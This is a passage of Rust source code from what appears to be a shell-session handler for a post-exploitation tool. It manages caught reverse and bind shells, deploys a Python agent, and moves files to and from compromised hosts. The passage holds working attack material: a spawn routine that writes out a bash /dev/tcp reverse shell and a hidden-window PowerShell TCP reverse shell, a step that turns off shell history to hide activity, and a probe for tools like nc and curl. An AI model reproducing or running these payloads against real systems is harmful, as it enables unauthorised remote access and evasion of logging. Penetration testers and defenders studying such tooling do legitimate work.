        if self.os == Some(Os::Windows) && response.contains('\x1b') {
            self.session_type = SessionType::Pty;
            self.echoing = true;
            self.pty_ready = true;
        }
        self.system = self.os.map(|o| o.as_str().to_string()).unwrap_or_default();
        self.hostname = self.peer_ip.clone();
        self.name = format!(
            "{}-{}-{}",
            self.hostname,
            self.peer_ip,
            self.system.to_uppercase()
        );
        if let Some(os) = self.os {
            if self.session_type == SessionType::Pty {
                self.pty_ready = true;
            }
            app.logger.debug(&format!(
                "Session {}: OS {} type {} interactive={} echoing={}",
                self.id,
                os.as_str(),
                self.session_type.as_str(),
                self.interactive,
                self.echoing
            ));
        }
        self.next_boot_step(app);
    }

    fn next_boot_step(&mut self, app: &mut App) {
        if self.closed {
            return;
        }
        let Some(step) = self.boot_steps.pop_front() else {
            self.after_boot(app);
            return;
        };
        let os = self.os.unwrap_or(Os::Unix);
        match &step {
            BootStep::Histfile => {
                self.start_marker_exec(
                    app,
                    "export HISTFILE=/dev/null HISTCONTROL=ignorespace 2>/dev/null",
                    PendingKindTag::Boot(step),
                    app.options.timeout_short,
                    MAX_CAPTURE,
                );
            }
            BootStep::Binaries => {
                if os == Os::Unix {
                    let binaries = "sh bash python python3 uname tty echo base64 wget curl tar rm stty find nc gzip chmod tr sed stat awk tail cut df id du cat mkfifo grep mktemp";
                    let cmd = format!("for i in {binaries}; do which $i 2>/dev/null || echo;done");
                    self.start_marker_exec(
                        app,
                        &cmd,
                        PendingKindTag::Boot(step),
                        app.options.timeout_long,
                        MAX_CAPTURE,
                    );
                    return;
                }
                self.handle_boot_result(app, step, PendingOutcome::Text(String::new()));
            }
            BootStep::SystemInfo => {
                let cmd = match os {
                    Os::Unix => {
                        let uname = self.bin("uname").unwrap_or_else(|| "uname".to_string());
                        format!(
                            "printf \"$({0} -n)\\t$({0} -s)\\t$({0} -m 2>/dev/null|grep -v unknown||{0} -p 2>/dev/null)\"",
                            uname
                        )
                    }
                    Os::Windows => "systeminfo".to_string(),
                };
                self.start_marker_or_agent_collect(app, step, &cmd);
            }
            BootStep::ShellPid => {
                if os == Os::Unix {
                    self.start_marker_exec(
                        app,
                        "echo $$",
                        PendingKindTag::Boot(step),
                        app.options.timeout_short,
                        MAX_CAPTURE,
                    );
                    return;
                }
                self.handle_boot_result(app, step, PendingOutcome::Text(String::new()));
            }
            BootStep::User => {
                let cmd = match os {
                    Os::Unix => "echo \"$(id -un)($(id -u))\"".to_string(),
                    Os::Windows => "whoami".to_string(),
                };
                self.start_marker_exec(
                    app,
                    &cmd,
                    PendingKindTag::Boot(step),
                    app.options.timeout_short,
                    MAX_CAPTURE,
                );
            }
            BootStep::Tty => {
                if os == Os::Unix {
                    self.start_marker_exec(
                        app,
                        "tty",
                        PendingKindTag::Boot(step),
                        app.options.timeout_short,
                        MAX_CAPTURE,
                    );
                    return;
                }
                self.handle_boot_result(app, step, PendingOutcome::Text(String::new()));
            }
            BootStep::Cwd => {
                let cmd = match os {
                    Os::Unix => {
                        let pid = self.shell_pid.clone().unwrap_or_else(|| "$$".to_string());
                        format!(
                            "readlink /proc/{pid}/cwd 2>/dev/null || lsof -p {pid} 2>/dev/null | awk '$4==\"cwd\" {{print $9;exit}}' | grep . || pwdx {pid} 2>/dev/null | awk '{{print $2;exit}}' | grep ."
                        )
                    }
                    Os::Windows => "cd".to_string(),
                };
                self.start_marker_exec(
                    app,
                    &cmd,
                    PendingKindTag::Boot(step),
                    app.options.timeout_short,
                    MAX_CAPTURE,
                );
            }
            BootStep::PythonVersion => {
                let py = self.python_bin.clone().unwrap_or_default();
                let q = util::shell_quote(&py);
                let cmd = format!("{q} -V 2>&1 || {q} --version 2>&1");
                self.start_marker_exec(
                    app,
                    &cmd,
                    PendingKindTag::Boot(step),
                    app.options.timeout_short,
                    MAX_CAPTURE,
                );
            }
            BootStep::Persistent1 => {
                if os == Os::Unix {
                    self.start_marker_exec(
                        app,
                        "echo $$",
                        PendingKindTag::Boot(step),
                        app.options.timeout_short,
                        MAX_CAPTURE,
                    );
                    return;
                }
                self.handle_boot_result(app, step, PendingOutcome::Text(String::new()));
            }
            BootStep::Persistent2 => {
                if os == Os::Unix {
                    self.start_marker_exec(
                        app,
                        "echo $$",
                        PendingKindTag::Boot(step),
                        app.options.timeout_short,
                        MAX_CAPTURE,
                    );
                    return;
                }
                self.handle_boot_result(app, step, PendingOutcome::Text(String::new()));
            }
            BootStep::Done => {
                self.after_boot(app);
            }
        }
    }

    fn start_marker_or_agent_collect(&mut self, app: &mut App, step: BootStep, cmd: &str) {
        if self.agent {
            self.start_agent_job(app, cmd, b'P', AgentPurpose::Collect, None);
        } else {
            self.start_marker_exec(
                app,
                cmd,
                PendingKindTag::Boot(step),
                app.options.timeout_long,
                MAX_CAPTURE,
            );
        }
    }

    fn handle_boot_result(&mut self, app: &mut App, step: BootStep, outcome: PendingOutcome) {
        let text = match outcome {
            PendingOutcome::Text(t) => t,
            PendingOutcome::Failed => String::new(),
        };
        match step {
            BootStep::Histfile => {}
            BootStep::Binaries => {
                let binaries = "sh bash python python3 uname tty echo base64 wget curl tar rm stty find nc gzip chmod tr sed stat awk tail cut df id du cat mkfifo grep mktemp";
                let lines: Vec<&str> = text.lines().collect();
                for (idx, name) in binaries.split_whitespace().enumerate() {
                    let path = lines
                        .get(idx)
                        .map(|s| s.trim().to_string())
                        .filter(|s| !s.is_empty() && s.starts_with('/'));
                    self.bins.insert(name.to_string(), path);
                }
                for missing in &app.options.no_bins {
                    self.bins.insert(missing.clone(), None);
                }
            }
            BootStep::SystemInfo => {
                if self.os == Some(Os::Unix) {
                    let parts: Vec<&str> = text.split('\t').collect();
                    if parts.len() >= 3 {
                        self.hostname = util::sanitize_meta(parts[0]);
                        self.system = util::sanitize_meta(parts[1]);
                        self.arch = util::sanitize_meta(parts[2]);
                    }
                } else {
                    self.parse_windows_systeminfo(&text);
                }
                self.rebuild_name();
            }
            BootStep::ShellPid => {
                if self.os == Some(Os::Unix)
                    && text.chars().all(|c| c.is_ascii_digit())
                    && !text.is_empty()
                {
                    self.shell_pid = Some(text);
                }
            }
            BootStep::User => {
                self.user = util::sanitize_meta(text.trim());
            }
            BootStep::Tty => {
                if text.starts_with('/') {
                    self.tty = Some(text);
                    self.session_type = SessionType::Pty;
                    self.pty_ready = true;
                }
            }
            BootStep::Cwd => {
                if !text.is_empty() {
                    self.cwd_cache = Some(text);
                }
            }
            BootStep::PythonVersion => {
                if let Some(caps) = regex::Regex::new(r"Python (\d+)\.(\d+)(?:\.(\d+))?")
                    .ok()
                    .and_then(|re| re.captures(&text))
                {
                    let major: u32 = caps
                        .get(1)
                        .and_then(|m| m.as_str().parse().ok())
                        .unwrap_or(0);
                    let minor: u32 = caps
                        .get(2)
                        .and_then(|m| m.as_str().parse().ok())
                        .unwrap_or(0);
                    let micro: u32 = caps
                        .get(3)
                        .and_then(|m| m.as_str().parse().ok())
                        .unwrap_or(0);
                    self.python_version = Some((major, minor, micro));
                }
            }
            BootStep::Persistent1 => {
                if !text.is_empty() && text.chars().all(|c| c.is_ascii_digit()) {
                    self.persistent_pid = Some(text);
                }
            }
            BootStep::Persistent2 => {
                if let Some(pid1) = self.persistent_pid.as_ref() {
                    if !text.is_empty() && text.chars().all(|c| c.is_ascii_digit()) {
                        self.has_persistent_shell = Some(*pid1 == text);
                        if *pid1 != text {
                            app.logger.warn(
                                "Non-persistent shell (fresh process per command); the Python agent cannot attach in-band",
                            );
                        }
                    }
                }
            }
            BootStep::Done => {}
        }
        self.next_boot_step(app);
    }

    fn parse_windows_systeminfo(&mut self, text: &str) {
        let cleaned: String = regex::Regex::new(r"\x1b\[[0-?]*[ -/]*[@-~]")
            .ok()
            .map(|re| re.replace_all(text, "").into_owned())
            .unwrap_or_else(|| text.to_string());
        let extract = |pattern: &str| -> String {
            regex::Regex::new(pattern)
                .ok()
                .and_then(|re| re.captures(&cleaned))
                .and_then(|c| c.get(1))
                .map(|m| m.as_str().trim().replace(' ', "_"))
                .unwrap_or_default()
        };
        self.hostname = util::sanitize_meta(&extract(r"(?m)^Host Name:\s+(.+)"));
        self.system = util::sanitize_meta(&extract(r"(?m)^OS Name:\s+(.+)"));
        self.arch = util::sanitize_meta(&extract(r"(?m)^System Type:\s+(.+)"));
    }

    fn rebuild_name(&mut self) {
        let host = if self.hostname.is_empty() {
            self.peer_ip.clone()
        } else {
            self.hostname.clone()
        };
        let system = if self.system.is_empty() {
            self.os
                .map(|o| o.as_str().to_uppercase())
                .unwrap_or_default()
        } else {
            self.system.to_uppercase()
        };
        let arch = if self.arch.is_empty() {
            String::new()
        } else {
            format!("-{}", self.arch)
        };
        self.name = format!("{}~{}-{}{}", host, self.peer_ip, system, arch);
        let safe = self.name.replace(['/', '\\'], "_");
        self.directory = self.log_directory_placeholder(&safe);
    }

    fn log_directory_placeholder(&self, safe: &str) -> PathBuf {
        // Rebuilt relative to the configured base directory in after_boot.
        PathBuf::from(safe)
    }

    fn after_boot(&mut self, app: &mut App) {
        if self.booting && !self.boot_steps.is_empty() {
            return;
        }
        // Unix upgrade path: probe the python interpreter, then deploy the agent.
        if self.os == Some(Os::Unix)
            && !app.options.no_upgrade
            && self.session_type != SessionType::Pty
            && !self.agent
            && self.python_version.is_none()
            && !self.upgrade_attempted
        {
            self.upgrade_attempted = true;
            self.python_bin = self.bin("python3").or_else(|| self.bin("python"));
            if self.python_bin.is_some() {
                self.boot_steps.push_back(BootStep::PythonVersion);
                self.boot_steps.push_back(BootStep::Done);
                self.next_boot_step(app);
                return;
            }
            self.finish_boot(app, true);
            self.start_standalone_python(app);
            return;
        }
        if self.os == Some(Os::Unix)
            && self.python_version.is_some()
            && !self.agent
            && self.upgrade_attempted
        {
            self.attempt_deploy_agent(app);
            return;
        }
        if self.os == Some(Os::Windows)
            && self.session_type != SessionType::Pty
            && !app.options.no_upgrade
            && !self.upgrade_attempted
        {
            self.upgrade_attempted = true;
            self.session_type = SessionType::Readline;
            app.logger.info("Added readline support...");
        }
        // If the probe already detected a PTY on the target.
        if self.tty.is_some() && self.session_type != SessionType::Pty {
            self.session_type = SessionType::Pty;
            self.pty_ready = true;
        }
        self.finish_boot(app, true);
    }

    fn attempt_deploy_agent(&mut self, app: &mut App) {
        let version = self.python_version.unwrap_or((0, 0, 0));
        let can_deploy = version >= (2, 3, 0);
        if !can_deploy {
            app.logger.error("Cannot deploy agent with remote Python.");
            self.upgrade_attempted = false;
            self.finish_boot(app, true);
            self.start_standalone_python(app);
            return;
        }
        if self.standalone_python.is_none() && self.session_dir(app).join(".noagent").exists() {
            app.logger
                .warn("Agent deployment disabled by .noagent marker");
            self.fallback_readline(app);
            return;
        }
        let shell = self
            .bin("bash")
            .or_else(|| self.bin("sh"))
            .unwrap_or_else(|| "/bin/sh".to_string());
        let sh_path = self
            .bin("sh")
            .or_else(|| self.bin("bash"))
            .unwrap_or_else(|| "/bin/sh".to_string());
        let py = self.python_bin.clone().unwrap_or_default();
        let python3 = version.0 >= 3;
        // Optional encrypted agent channel: a per-session random salt plus the
        // passphrase travels in the (plaintext, in-band) deploy command; all
        // TLV frames afterwards are encrypted.
        let crypto_pair = app.options.key.as_ref().map(|pass| {
            let mut salt = [0u8; 16];
            let _ = crate::util::fill_random(&mut salt);
            (pass.clone(), salt)
        });
        if let Some((pass, salt)) = crypto_pair.as_ref() {
            self.pending_cipher = Some(crate::crypto::KeySet::new(pass, salt));
        }
        let crypto_arg = crypto_pair.as_ref().map(|(p, s)| (p.as_str(), s));
        let deploy = match agent::deploy_command(
            &py,
            &shell,
            &sh_path,
            app.options.network_buffer_size,
            python3,
            crypto_arg,
        ) {
            Ok(d) => d,
            Err(e) => {
                app.logger.error(&format!("Agent build failed: {e}"));
                self.fallback_readline(app);
                return;
            }
        };
        app.logger.debug("Attempting to deploy Python Agent...");
        let cmd = format!(
            "export TERM=xterm-256color; export SHELL={}; {}\n",
            util::shell_quote(&shell),
            deploy
        );
        self.send_bytes(cmd.as_bytes());
        let now = Instant::now();
        self.pending = Some(PendingShell {
            tag: PendingKindTag::DeployAgent,
            kind: PendingKind::Raw {
                expect: Expect::DeployAgent,
            },
            buffer: Vec::new(),
            deadline: now + Duration::from_secs(app.options.timeout_long.max(1)),
            max_capture: 4 * 1024 * 1024,
            truncated: false,
        });
    }

    fn try_finish_deploy(&mut self, app: &mut App) -> bool {
        let Some(pending) = self.pending.as_ref() else {
            return false;
        };
        // Find a complete SHELL frame anywhere in the buffer. Incomplete
        // header-shaped candidates do not stop the scan: a later position can
        // still contain a complete frame.
        let buf = &pending.buffer;
        let mut found: Option<(usize, Frame)> = None;
        let mut pos = 0usize;
        while pos + 3 <= buf.len() {
            let len = u16::from_be_bytes([buf[pos], buf[pos + 1]]) as usize;
            if len == 0 || len > messenger::MAX_PAYLOAD + 1 {
                pos += 1;
                continue;
            }
            if buf[pos + 2] != messenger::SHELL {
                pos += 1;
                continue;
            }
            let total = 2 + len;
            if pos + total > buf.len() {
                pos += 1;
                continue;
            }
            let data = buf[pos + 3..pos + total].to_vec();
            found = Some((
                pos,
                Frame {
                    kind: messenger::SHELL,
                    data,
                },
            ));
            break;
        }
        let Some((start, frame)) = found else {
            return false;
        };
        let rest = pending.buffer[start..].to_vec();
        let pending = match self.pending.take() {
            Some(p) => p,
            None => return false,
        };
        let _ = pending;
        self.agent = true;
        // Activate the encrypted channel exactly when the agent is live.
        self.cipher = self.pending_cipher.take();
        self.session_type = SessionType::Pty;
        self.interactive = true;
        self.echoing = true;
        self.pty_ready = true;
        self.prompt = frame.data.clone();
        self.messenger.reset();
        match self.messenger.feed(&rest) {
            Ok(frames) => {
                for frame in frames {
                    if frame.kind == messenger::SHELL && !frame.data.is_empty() {
                        self.prompt = frame.data;
                    }
                }
            }
            Err(e) => app
                .logger
                .debug(&format!("agent frame parse after deploy: {e}")),
        }
        app.logger.info("Agent deployed via Python");
        self.send_resize(app);
        self.finish_boot(app, true);
        true
    }

    fn fallback_readline(&mut self, app: &mut App) {
        app.logger.info("Readline support enabled");
        self.session_type = SessionType::Readline;
        self.pty_ready = false;
        self.finish_boot(app, true);
    }

    fn finish_boot(&mut self, app: &mut App, _ready: bool) {
        // Ensure name and directory are final.
        if self.hostname.is_empty() {
            self.hostname = self.peer_ip.clone();
        }
        self.rebuild_name();
        let base = app.options.basedir.clone();
        let safe = self.name.replace(['/', '\\'], "_");
        self.directory = base.join("sessions").join(&safe);
        let dir = self.directory.clone();
        if let Err(e) = self.log.activate(&dir, &self.user, &app.options) {
            app.logger
                .debug(&format!("cannot activate session log: {e}"));
        }
        if !self.prompt.is_empty() {
            self.log.record(&self.prompt.clone(), false);
        }
        self.booting = false;
        self.is_new = false;
        self.send_resize(app);
        app.logger.info(&format!(
            "[New {} Shell] => Session ID <{}> {}@{} ({})",
            match self.source {
                "reverse" => "Reverse",
                _ => "Bind",
            },
            self.id,
            if self.user.is_empty() {
                "N/A"
            } else {
                &self.user
            },
            self.name,
            self.session_type.as_str()
        ));
        // Deferred: this session is currently taken out of the sessions map,
        // so the App must fire on_session_ready after put_session re-inserts.
        self.pending_ready = true;
        self.drive_tasks(app);
    }

    /// Launch the configured target binary path.
    fn bin(&self, name: &str) -> Option<String> {
        self.bins
            .get(name)
            .and_then(|v| v.clone())
            .filter(|p| !p.is_empty())
    }

    // ---------------------------------------------------------------------
    // Shell exec helpers
    // ---------------------------------------------------------------------

    /// Send a marker-wrapped shell command and wait for completion.
    fn start_marker_exec(
        &mut self,
        _app: &mut App,
        cmd: &str,
        tag: PendingKindTag,
        timeout_secs: u64,
        max_capture: usize,
    ) {
        let name1 = util::rand_alpha(10).unwrap_or_else(|_| "aaaaaaaaaa".to_string());
        let val1 = util::rand_alpha(10).unwrap_or_else(|_| "bbbbbbbbbb".to_string());
        let name2 = util::rand_alpha(10).unwrap_or_else(|_| "cccccccccc".to_string());
        let val2 = util::rand_alpha(10).unwrap_or_else(|_| "dddddddddd".to_string());
        let os = self.os.unwrap_or(Os::Unix);
        let payload = match (os, self.subtype) {
            (Os::Unix, _) => format!(
                " {name1}={val1} {name2}={val2};printf ${name1}${name2};{cmd};printf ${name2}${name1}\n"
            ),
            (Os::Windows, Some(ShellSubtype::Psh)) => format!(
                "$env:{name1}=\"{val1}\";$env:{name2}=\"{val2}\"\r\necho $env:{name1}$env:{name2};{cmd};echo $env:{name2}$env:{name1}\r\n"
            ),
            (Os::Windows, _) => format!(
                "set {name1}={val1}&set {name2}={val2}\r\necho %{name1}%%{name2}%&{cmd}&echo %{name2}%%{name1}%\r\n"
            ),
        };
        self.send_bytes(payload.as_bytes());
        let now = Instant::now();
        self.pending = Some(PendingShell {
            tag,
            kind: PendingKind::Marker {
                start: format!("{val1}{val2}"),
                end: format!("{val2}{val1}"),
            },
            buffer: Vec::new(),
            deadline: now + Duration::from_secs(timeout_secs.max(1)),
            max_capture,
            truncated: false,
        });
    }

    /// Start an agent EXEC job.
    pub fn start_agent_job(
        &mut self,
        app: &mut App,
        cmd: &str,
        kind: u8,
        purpose: AgentPurpose,
        deadline: Option<Instant>,
    ) {
        let max_cmd = app.options.max_agent_command();
        if cmd.len() > max_cmd {
            app.logger.error(&format!(
                "Command too long for agent: {} bytes (max {})",
                cmd.len(),
                max_cmd
            ));
            // Clear the task so the session is not wedged forever.
            self.current_task = None;
            self.drive_tasks(app);
            return;
        }
        let stdin_id = self.next_stream_id();
        let stdout_id = self.next_stream_id();
        let stderr_id = self.next_stream_id();
        match messenger::exec_frame(kind, stdin_id, stdout_id, stderr_id, cmd.as_bytes()) {
            Ok(frame) => self.send_tlv_frame(&frame),
            Err(e) => {
                app.logger.error(&format!("agent exec frame failed: {e}"));
                self.current_task = None;
                self.drive_tasks(app);
                return;
            }
        }
        // Close stdin (no input) unless the caller streams data.
        if let Ok(close) = messenger::stream_frame(stdin_id, &[]) {
            self.send_tlv_frame(&close);
        }
        self.agent_job = Some(AgentJob {
            purpose,
            stdout_id,
            stderr_id,
            out: Vec::new(),
            err: Vec::new(),
            out_closed: false,
            err_closed: false,
            deadline,
            max_capture: MAX_CAPTURE,
            truncated: false,
            spool: None,
        });
    }

    fn next_stream_id(&mut self) -> [u8; 2] {
        self.stream_next = self.stream_next.wrapping_add(1);
        if self.stream_next == 0 {
            self.stream_next = 1;
        }
        self.stream_next.to_be_bytes()
    }

    fn send_resize(&mut self, app: &App) {
        if !self.agent {
            return;
        }
        let (cols, rows) = crate::platform::terminal_size();
        let _ = app;
        if let Ok(frame) = messenger::resize_frame(rows as u16, cols as u16) {
            self.send_tlv_frame(&frame);
        }
    }

    /// Propagate a host terminal resize to an agent session.
    pub fn on_host_resize(&mut self) {
        if self.agent {
            let (cols, rows) = crate::platform::terminal_size();
            if let Ok(frame) = messenger::resize_frame(rows as u16, cols as u16) {
                self.send_tlv_frame(&frame);
            }
        }
    }

    /// Send raw shell input from the attached terminal.
    pub fn send_terminal_input(&mut self, app: &mut App, data: &[u8], record: bool) {
        if record {
            self.log.record(data, true);
        }
        if self.agent {
            if let Ok(frame) = messenger::shell_frame(data) {
                self.send_tlv_frame(&frame);
            }
        } else {
            self.send_bytes(data);
        }
        let _ = app;
    }

    /// Send a line to a Readline session.
    pub fn send_line(&mut self, line: &str) {
        let mut data = line.as_bytes().to_vec();
        data.push(b'\n');
        self.log.record(&data, true);
        if self.agent {
            if let Ok(frame) = messenger::shell_frame(&data) {
                self.send_tlv_frame(&frame);
            }
        } else {
            self.send_bytes(&data);
        }
    }

    // ---------------------------------------------------------------------
    // Timers
    // ---------------------------------------------------------------------

    /// Advance timeouts; returns next deadline if any.
    pub fn tick(&mut self, app: &mut App) -> Option<Instant> {
        let now = Instant::now();
        if let Some(pending) = self.pending.as_ref() {
            if now >= pending.deadline {
                if matches!(
                    pending.kind,
                    PendingKind::Raw {
                        expect: Expect::Determine { .. }
                    }
                ) {
                    self.closed = true;
                    return None;
                }
                let tag = pending.tag.clone();
                if tag == PendingKindTag::DeployAgent {
                    app.logger
                        .error("The shell became unresponsive during agent deployment");
                    self.pending = None;
                    self.pending_cipher = None;
                    self.upgrade_attempted = true;
                    let marker = self.directory.join(".noagent");
                    if std::fs::write(&marker, b"").is_ok() {
                        app.logger.warn(
                            "Marked .noagent; future sessions on this host will skip agent deployment",
                        );
                    }
                    self.fallback_readline(app);
                } else {
                    self.complete_pending(app, PendingOutcome::Failed);
                }
            }
        }
        if let Some(job) = self.agent_job.as_ref() {
            if let Some(deadline) = job.deadline {
                if now >= deadline {
                    app.logger.debug("Agent exec timed out");
                    self.finish_agent_job(app, Some("timeout".to_string()));
                }
            }
        }
        if self.ready() {
            self.drive_tasks(app);
        }
        if self.ready() {
            if let Some(pending) = self.pending.as_ref() {
                return Some(pending.deadline);
            }
            if let Some(job) = self.agent_job.as_ref() {
                return job.deadline;
            }
        }
        None
    }

    /// Force a session upgrade from the menu.
    pub fn force_upgrade(&mut self, app: &mut App) {
        if self.agent {
            app.logger.warn("Python Agent is already deployed");
            return;
        }
        if self.os == Some(Os::Windows) {
            self.tasks.push_back(Task::Upgrade);
            self.drive_tasks(app);
            return;
        }
        self.upgrade_attempted = true;
        self.python_bin = self.bin("python3").or_else(|| self.bin("python"));
        if self.python_bin.is_some() {
            // push_front order matters: the last push runs first, so Done
            // goes first to yield [PythonVersion, Done].
            self.boot_steps.push_front(BootStep::Done);
            self.boot_steps.push_front(BootStep::PythonVersion);
            self.pending = None;
            self.agent_job = None;
            self.next_boot_step(app);
        } else {
            self.finish_boot(app, true);
            self.start_standalone_python(app);
        }
    }

    // ---------------------------------------------------------------------
    // Task machinery
    // ---------------------------------------------------------------------

    fn drive_tasks(&mut self, app: &mut App) {
        if !self.ready()
            || self.pending.is_some()
            || self.agent_job.is_some()
            || self.current_task.is_some()
            || self.preparing_upload
        {
            return;
        }
        let Some(task) = self.tasks.pop_front() else {
            return;
        };
        match task {
            Task::ExecPrint(cmd) => {
                self.current_task = Some(TaskRun::ExecPrint);
                if self.agent {
                    self.start_agent_job(app, &cmd, b'S', AgentPurpose::Print, None);
                } else {
                    self.start_marker_exec(
                        app,
                        &cmd,
                        PendingKindTag::Task,
                        app.options.timeout_long,
                        MAX_CAPTURE,
                    );
                }
            }
            Task::ExecCollect { cmd, mcp } => {
                self.current_task = Some(TaskRun::ExecCollect { mcp });
                if self.agent {
                    self.start_agent_job(
                        app,
                        &cmd,
                        b'S',
                        AgentPurpose::Collect,
                        Some(
                            Instant::now() + Duration::from_secs(app.options.timeout_short.max(1)),
                        ),
                    );
                } else {
                    self.start_marker_exec(
                        app,
                        &cmd,
                        PendingKindTag::Task,
                        app.options.timeout_short,
                        MAX_CAPTURE,
                    );
                }
            }
            Task::Upload {
                items,
                remote_dir,
                mcp,
                follow_up,
            } => {
                // Prepare files on the worker pool (HTTP downloads, tar packing).
                let options = app.options.clone();
                let session_id = self.id;
                let mcp_for_err = mcp.clone();
                let mcp_for_job = mcp.clone();
                self.preparing_upload = true;
                let submitted = app.worker.submit(move || {
                    let prepared = crate::transfer::upload::prepare_upload_items(&items, &options);
                    Box::new(move |app| match prepared {
                        Ok(files) => {
                            app.queue_session_task(
                                session_id,
                                Task::UploadPrepared {
                                    files,
                                    remote_dir,
                                    mcp: mcp_for_job,
                                    follow_up,
                                },
                            );
                        }
                        Err(e) => {
                            app.logger.error(&format!("upload preparation failed: {e}"));
                            app.clear_session_upload_prep(session_id);
                            if let Some(p) = mcp_for_err {
                                app.mcp_complete_upload(&p, Err(e.to_string()));
                            }
                        }
                    })
                });
                if !submitted {
                    self.preparing_upload = false;
                    app.logger.error("Worker queue is full; upload rejected");
                    if let Some(p) = mcp {
                        app.mcp_complete_upload(&p, Err("worker queue is full".to_string()));
                    }
                }
            }
            Task::UploadPrepared {
                files,
                remote_dir,
                mcp,
                follow_up,
            } => {
                if self.agent && self.os == Some(Os::Unix) && self.session_type == SessionType::Pty
                {
                    // fallthrough handled by Upload run below using agent path
                }
                let remote_dir = remote_dir
                    .or_else(|| self.cwd_cache.clone())
                    .unwrap_or_else(|| self.default_remote_dir());
                self.current_task = Some(TaskRun::Upload {
                    files,
                    remote_dir,
                    index: 0,
                    stage: UploadStage::Finalize {
                        temp_path: String::new(),
                        dest_path: String::new(),
                        is_archive: false,
                        remote_dir: String::new(),
                    },
                    mcp,
                    uploaded: Vec::new(),
                    follow_up,
                    stream: None,
                });
                self.start_next_upload(app);
            }
            Task::Download {
                items,
                dest,
                open_after,
                mcp,
            } => {
                let dest = dest
                    .or_else(|| {
                        if !app.options.download_folder.is_empty() {
                            Some(app.options.download_folder.clone())
                        } else {
                            None
                        }
                    })
                    .map(PathBuf::from)
                    .unwrap_or_else(|| {
                        std::env::current_dir().unwrap_or_else(|_| PathBuf::from("."))
                    });
                let (command, win) = self.build_windows_download(app, &items, &dest);
                let items_ref = items.clone();
                self.current_task = Some(TaskRun::Download {
                    items,
                    dest,
                    open_after,
                    mcp,
                    win,
                });
                if self.agent && self.os == Some(Os::Unix) {
                    // Binary tar streamed over TLV and spooled to disk: no
                    // capture limit and no base64 overhead.
                    let quoted = self.build_download_items(&items_ref);
                    self.start_download_stream(app, &format!("tar czf - -- {quoted}"));
                } else {
                    let command = match command {
                        Some(c) => c,
                        None => self.build_download_command(&items_ref),
                    };
                    self.start_marker_exec(
                        app,
                        &command,
                        PendingKindTag::Task,
                        app.options.timeout_long,
                        DOWNLOAD_CAPTURE,
                    );
                }
            }
            Task::Script { content } => {
                if self.os == Some(Os::Unix) {
                    use base64::Engine;
                    let b64 = base64::engine::general_purpose::STANDARD.encode(&content);
                    let shell = self.bin("sh").unwrap_or_else(|| "/bin/sh".to_string());
                    let cmd = format!("printf '%s' '{}' | base64 -d | {}", b64, shell);
                    self.current_task = Some(TaskRun::Script);
                    if self.agent {
                        self.start_agent_job(app, &cmd, b'S', AgentPurpose::Print, None);
                    } else {
                        self.start_marker_exec(
                            app,
                            &cmd,
                            PendingKindTag::Task,
                            app.options.timeout_long,
                            MAX_CAPTURE,
                        );
                    }
                } else {
                    app.logger.error("script is supported on Unix targets only");
                }
            }
            Task::Spawn { port, host } => {
                let host = host.unwrap_or_else(|| self.local_host.clone());
                let port = port.unwrap_or(self.local_port);
                let cmd = match self.os {
                    Some(Os::Unix) => format!("(bash >& /dev/tcp/{host}/{port} 0>&1) &"),
                    Some(Os::Windows) => {
                        // PS single-quote strings: escape embedded quotes so
                        // a hostile host string cannot break out.
                        let host_ps = host.replace('\'', "''");
                        format!(
                            "powershell -nop -w hidden -c \"$c=New-Object Net.Sockets.TcpClient('{host_ps}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String)+'PS '+(pwd).Path+'> ';$x=([Text.Encoding]::ASCII).GetBytes($r);$s.Write($x,0,$x.Length);$s.Flush()}}\" &"
                        )
                    }
                    None => return,
                };
                app.logger
                    .info(&format!("Spawning new shell to {}:{}", host, port));
                self.current_task = Some(TaskRun::Spawn);
                if self.agent {
                    self.start_agent_job(app, &cmd, b'S', AgentPurpose::Print, None);
                } else {
                    self.start_marker_exec(
                        app,
                        &cmd,
                        PendingKindTag::Task,
                        app.options.timeout_short,
                        MAX_CAPTURE,
                    );
                }
            }
            Task::Upgrade => {
                if self.os == Some(Os::Windows) && self.session_type != SessionType::Pty {
                    let url = crate::modules::urls::url("conptyshell").unwrap_or("");
                    let shell_cmd = self.subtype != Some(ShellSubtype::Psh);
                    self.tasks.push_back(Task::Upload {
                        items: vec![url.to_string()],
                        remote_dir: None,
                        mcp: None,
                        follow_up: Some(FollowUp::UpgradeConPty { shell_cmd }),
                    });
                } else {
                    self.force_upgrade(app);
                }
            }
            Task::PortFwd {
                lhost,
                lport,
                rhost,
                rport,
            } => {
                app.start_portfwd(self.id, &lhost, lport, &rhost, rport);
            }
            Task::ChangeCwd { path } => {
                let clean = util::shell_unescape(&path);
                let cmd = match self.os {
                    Some(Os::Windows) => format!("cd /d \"{}\" && cd", path.replace('"', "")),
                    _ => format!("cd {} && pwd", util::shell_quote(&clean)),
                };
                self.current_task = Some(TaskRun::ChangeCwd { path });
                if self.agent {
                    self.start_agent_job(
                        app,
                        &cmd,
                        b'S',
                        AgentPurpose::Collect,
                        Some(
                            Instant::now() + Duration::from_secs(app.options.timeout_short.max(1)),
                        ),
                    );
                } else {
                    self.start_marker_exec(
                        app,
                        &cmd,
                        PendingKindTag::Task,
                        app.options.timeout_short,
                        MAX_CAPTURE,
                    );
                }
            }
        }
    }

    fn default_remote_dir(&self) -> String {
        match self.os {
            Some(Os::Windows) => ".".to_string(),
            _ => self.cwd_cache.clone().unwrap_or_else(|| ".".to_string()),
        }
    }

    /// Shell-quoted download items for the streaming tar command.
    fn build_download_items(&self, items: &[String]) -> String {
        let mut quoted = Vec::new();
        for item in items {
            if item.contains('*') || item.contains('?') || item.contains('[') {
                quoted.push(item.clone());
            } else {
                quoted.push(util::shell_quote(item));
            }
        }
        quoted.join(" ")
    }

    /// Start a binary tar.gz download streamed over the agent channel and
    /// spooled to a local file (no capture limit).
    fn start_download_stream(&mut self, app: &mut App, cmd: &str) {
        let stdin_id = self.next_stream_id();
        let stdout_id = self.next_stream_id();
        let stderr_id = self.next_stream_id();
        let frame = messenger::exec_frame(b'S', stdin_id, stdout_id, stderr_id, cmd.as_bytes());
        match frame {
            Ok(frame) => self.send_tlv_frame(&frame),
            Err(e) => {
                app.logger.error(&format!("download exec failed: {e}"));
                self.current_task = None;
                self.drive_tasks(app);
                return;
            }
        }
        if let Ok(close) = messenger::stream_frame(stdin_id, &[]) {
            self.send_tlv_frame(&close);
        }
        // Spool into the session directory; removed after extraction.
